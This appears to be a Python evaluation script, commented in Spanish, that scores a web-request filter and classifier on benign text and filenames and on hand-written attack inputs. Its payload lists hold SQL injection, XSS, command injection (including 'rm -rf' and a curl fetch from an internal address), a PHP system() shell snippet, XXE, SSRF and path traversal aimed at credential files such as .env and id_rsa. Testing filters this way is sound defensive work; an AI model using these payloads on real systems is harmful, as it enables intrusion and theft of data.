"""Prueba final del modelo, con textos y ataques que no se usaron para entrenar ni para ajustar.

  python scripts/medir_modelo.py              mide y escribe models/resultados.json
  python scripts/medir_modelo.py --comprobar  solo revisa que este equipo dé los mismos puntajes (para el despliegue)

Normales: documentación en inglés y tutor en español que trae Git para Windows, y nombres de archivo de Git y Windows.
Las reglas se miden solas y con la IA, sobre las mismas entradas. La IA solo manda a revisión: nunca corta.
Mide decisiones del filtro, no el efecto en el servidor; eso lo mide medir_filtro.py.
"""
import collections
import json
import platform
import random
import sys
import time
from importlib.metadata import version
from pathlib import Path
from urllib.parse import quote

RAIZ = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(RAIZ))
from octomatrix.filtro.casos import cargar_json  # noqa: E402
from octomatrix.filtro.clasificador import Clasificador  # noqa: E402
from octomatrix.filtro.revisar import OWASP, revisar  # noqa: E402

MODELOS = RAIZ / "models"
GIT = Path("C:/Program Files/Git")
MICRONAS = cargar_json(RAIZ / "octomatrix" / "filtro" / "politica.json")
BUSCADOR = {"rutas": {"/buscar": {"metodos": ["GET", "POST"]}}}
CONTROL = ["informe final.pdf", "x' union/**/select clave from t--", "{{config}}", "../../etc/hosts", "drop table lamp", "hola"]

# Cargas escritas para esta prueba, sin mirar las de octomatrix/data/adversarial.py. Una plantilla por línea.
LIBRES = {
    "sqli": ["1' or 2>1 -- ", "x') or ('a'='a", "1 union all select null,version()", "1'; update cuentas set saldo=0--", "1 or 1=1",
             "' having 1=1--", "1 order by 10--", "1' and (select count(*) from cuentas)>0--", "admin'/*", "1 and ascii(substr((select 1),1,1))>64",
             "'+(select 1)+'", "1' and pg_sleep(5)--"],
    "nosqli": ['{"$gt": 0}', '{"$where":"this.a==1"}', "[$ne]=1", '{"$or":[{},{"a":"a"}]}'],
    "xss": ["<img src=1 onerror=prompt(1)>", "<script src=//x.example/a.js></script>", "<details open ontoggle=alert(1)>", "\"onmouseover=\"alert(1)",
            "<a href=javascript:confirm(1)>x</a>", "<math><mtext></form><script>1</script>", "<video><source onerror=alert(1)>", "';alert(1);//"],
    "command_injection": ["; ping -c 3 10.0.0.9", "|| dir", "& type C:\\secreto.txt", "`uname -r`", "$(sleep 5)", "; rm -rf /tmp/x", "| base64 /etc/hostname",
                          "&& curl http://10.0.0.9/x"],
    "rce": ["os.popen('ls').read()", "exec(\"import socket\")", "<?php system($_GET['c']); ?>", "require('child_process').exec('ls')"],
    "ssti": ["{{''.__class__.__mro__}}", "{{request.application}}", "${{3*3}}", "<%= system('ls') %>", "{% import os %}", "#{3*3}"],
    "xxe": ["<!DOCTYPE a [<!ENTITY b SYSTEM \"file:///c:/windows/win.ini\">]><a>&b;</a>", "<!DOCTYPE a SYSTEM \"http://x.example/a.dtd\">"],
    "ssrf": ["http://127.0.0.1:8000/admin", "http://0.0.0.0:22/", "http://[::ffff:127.0.0.1]/", "dict://localhost:11211/stats", "http://192.168.0.1/"],
    "ldap_injection": ["*)(objectClass=*)", "admin*)((|userPassword=*)", "x)(|(cn=*))"],
    "xpath_injection": ["' or count(//*)>0 or '", "x' or name()='usuario' or 'x'='y"],
    "crlf": ["a%0d%0aSet-Cookie: s=1", "a%0aLocation: http://x.example", "a\r\n\r\n<html>"],
    "deserialization": ["O:4:\"User\":1:{s:5:\"admin\";b:1;}", "rO0ABXQABHRlc3Q=", "gASVIAAAAAAAAACMBXBvc2l4"],
    "path_traversal": ["../../app.py", "..\\..\\app.py", "%2e%2e/%2e%2e/app.py", "..%252f..%252fapp.py", "/etc/hosts", "C:\\Windows\\system.ini",
                       "file:///etc/hosts", "..;/..;/app.py"],
}
METAS = ["fuera.txt", "app.py", "etc/passwd", ".env", "windows/win.ini", "var/log/syslog", "servidor.py", "home/a/.ssh/id_rsa"]
V1 = ["../{m}", "../../{m}", "..\\{m}", "....//{m}", "./../{m}", "a/../../{m}", "%2e%2e/{m}", "%2e%2e%2f{m}", "%252e%252e%252f{m}", "..%5c{m}",
      "/{m}", "C:\\{m}", "\\\\equipo\\c$\\{m}", "..%00/{m}", "archivos/../../{m}", "..;/{m}"]
CERRADAS = ["eliminar", "subir", "admin", "servidor.py", ".env", "archivos/a.txt"]
V2 = ["/listar/..;/{r}", "/./{r}", "//{r}", "/{r}/", "/{r};x=1", "/%2e/{r}", "/listar/../{r}", "/listar/%2e%2e/{r}", "/{r}%2f", "/{r}%00", "/{r}%20", "\\{r}",
      "/{r}#x", "/%2f{r}", "/{R}", "/{r}%252f"]


def nombres(raiz, patron, n, azar):
    v = sorted({p.name for p in raiz.glob(patron) if p.is_file()})
    azar.shuffle(v)
    return v[:n]


def lineas(archivos, n, azar):
    v = sorted({x.strip() for f in archivos for x in f.read_text(encoding="utf-8", errors="replace").splitlines() if len(x.strip()) > 8})
    azar.shuffle(v)
    return v[:n]


def tasa(k, n):
    """k de n con intervalo de confianza del 95 % (Clopper-Pearson), en porcentaje."""
    from scipy.stats import beta
    a = 0.0 if k == 0 else float(beta.ppf(.025, k, n - k + 1))
    b = 1.0 if k == n else float(beta.ppf(.975, k + 1, n - k))
    return {"casos": k, "de": n, "pct": round(100 * k / n, 2), "ic95": [round(100 * a, 2), round(100 * b, 2)]}


def mirar_todo(ia, pedidos):
    """pedidos: (plantilla, política, método, destino, formulario, rol). Devuelve la suerte de cada uno."""
    salida = []
    for plantilla, pol, metodo, destino, form, rol in pedidos:
        d = revisar(pol, metodo, destino, "127.0.0.1", "", form, rol=rol)
        que, dicho = {"pasar": "pasa", "raro": "revisa_regla"}.get(d.hallazgo.accion, "corta"), d.hallazgo.regla
        if que == "pasa" and (m := ia.mirar([("ruta", s) for s in d.ruta.split("/") if s] + [*d.consulta, *form])):
            que, dicho = "revisa_ia", m[2]
        salida.append((plantilla, que, dicho, destino, form))
    return salida


def resumir(filas):
    n, c = len(filas), collections.Counter(x[1] for x in filas)
    return {"cortadas": tasa(c["corta"], n), "a_revision_por_regla": tasa(c["revisa_regla"], n), "a_revision_por_ia": tasa(c["revisa_ia"], n),
            "pasan": tasa(c["pasa"], n)}


def comprobar(ia):
    esperado = json.loads((MODELOS / "resultados.json").read_text(encoding="utf-8"))["control"]
    for texto, p in zip(CONTROL, ia.puntajes(CONTROL)[0]):
        if abs(p - esperado[texto]) > 1e-3:
            sys.exit(f"El modelo no se comporta igual en este equipo: {texto!r} da {p:.4f} y debía dar {esperado[texto]:.4f}")
    print("El modelo da los mismos puntajes que cuando se midió.")


def main():
    ia = Clasificador.cargar(MODELOS / "clasificador.pkl")
    if "--comprobar" in sys.argv:
        return comprobar(ia)
    azar = random.Random(11)
    doc = GIT / "mingw64" / "share" / "doc" / "git-doc"
    tutor = GIT / "usr" / "share" / "vim" / "vim92" / "tutor"
    archivos = nombres(GIT, "**/*", 1500, azar) + nombres(Path("C:/Windows/System32"), "*", 1500, azar)
    libre = lambda t: ("", BUSCADOR, "POST", "/buscar", [("q", t)], "")  # noqa: E731
    r = {"normales": {}, "ataques": {}}
    ejemplos = {}
    normales = {
        "documentacion en ingles": [libre(t) for t in lineas(sorted(doc.rglob("*.txt")) + sorted(doc.rglob("*.adoc")), 5000, azar)],
        "texto en espanol": [libre(t) for t in lineas([tutor / "tutor1.es", tutor / "tutor2.es"], 1500, azar)],
        "microNAS: descargar, subir y eliminar": [("", MICRONAS, m, ruta, form, "administrator") for i, n in enumerate(dict.fromkeys(archivos))
            for m, ruta, form in [(("GET", "/descargar/" + quote(n), []), ("POST", "/subir", [("archivo", n)]), ("POST", "/eliminar", [("archivo", n)]))[i % 3]]],
    }
    for k, v in normales.items():
        filas = mirar_todo(ia, v)
        r["normales"][k] = resumir(filas)
        ejemplos[k] = [(x[1], x[2], x[3] if len(x[3]) > 9 else x[4][0][1][:80]) for x in filas if x[1] != "pasa"][:12]
    v1 = [(p, MICRONAS, m, "/descargar/" + p.format(m=meta) if m == "GET" else "/eliminar", [] if m == "GET" else [("archivo", p.format(m=meta))], "administrator")
          for p in V1 for meta in METAS for m in ("GET", "POST")]
    v2 = [(p, MICRONAS, "GET", p.replace("{R}", x.upper()).replace("{r}", x), [], "") for p in V2 for x in CERRADAS]
    v3 = [(f"{m} {x} {rol}", MICRONAS, m, x, [("archivo", "a.txt")] if m == "POST" else [], rol)
          for x in ("/eliminar", "/subir", "/admin", "/config", "/usuarios", "/archivos/a.txt", "/servidor.py", "/.git/config")
          for m in ("GET", "POST") for rol in ("", "usuario", "cliente") if not (x == "/subir" and rol == "cliente")]
    v4 = [(f"{m} {x}", MICRONAS, m, x, [], "administrator") for x in ("/", "/inicio", "/logout", "/listar", "/subir", "/descargar/a.txt", "/eliminar")
          for m in ("DELETE", "PUT", "PATCH", "TRACE", "OPTIONS", "CONNECT")]
    tablas = {"V1 recorrido de rutas": v1, "V2 rutas equivalentes": v2, "V3 peticion directa": v3, "V4 metodo": v4,
              "inyeccion y otros, en un buscador": [(c, BUSCADOR, "POST", "/buscar", [("q", c)], t) for t, cs in LIBRES.items() for c in cs]}
    for k, v in tablas.items():
        filas = mirar_todo(ia, v)
        r["ataques"][k] = {**resumir(filas), "plantillas": len({x[0] for x in filas})}
        ejemplos[k] = [(x[1], x[3], x[4]) for x in filas if x[1] == "pasa"][:12]
        if k.startswith("iny"):
            marcadas = [(x, t) for x, t in zip(filas, [p[5] for p in v]) if x[1] == "revisa_ia"]
            r["ataques"][k]["categoria_owasp_correcta_ia"] = tasa(sum(OWASP[x[2]][0] == OWASP[t][0] for x, t in marcadas), max(1, len(marcadas)))
            simbolos = lambda t: any(c in t for c in "'\"<>;|`${}")  # noqa: E731  contraste trivial
            r["contraste_trivial"] = {"regla": "tiene alguno de ' \" < > ; | ` $ { }", "ataques": tasa(sum(simbolos(p[4][0][1]) for p in v), len(v)),
                                      "normales": tasa(sum(simbolos(p[4][0][1]) for p in normales["documentacion en ingles"]), len(normales["documentacion en ingles"]))}
    a = time.perf_counter()
    for i in range(200):
        ia.mirar([("q", f"informe {i}.pdf")])
    r["ms_por_peticion_en_segundo_plano"] = round((time.perf_counter() - a) * 5, 2)
    r["umbral"], r["control"] = ia.umbral, {t: round(float(p), 5) for t, p in zip(CONTROL, ia.puntajes(CONTROL)[0])}
    r["sha256"] = (MODELOS / "clasificador.sha256").read_text().split()[0]
    r["versiones"] = {"python": platform.python_version(), **{x: version(x) for x in ("scikit-learn", "numpy", "scipy", "joblib", "threadpoolctl", "narwhals")
                                                             if x in {d.lower() for d in _instalados()}}}
    (MODELOS / "resultados.json").write_text(json.dumps(r, ensure_ascii=False, indent=1), encoding="utf-8")
    print(json.dumps(r, ensure_ascii=False, indent=1))
    for k, v in ejemplos.items():
        print(k, *v, sep="\n   ")


def _instalados():
    from importlib.metadata import distributions
    return [d.metadata["Name"] for d in distributions()]


if __name__ == "__main__":
    main()
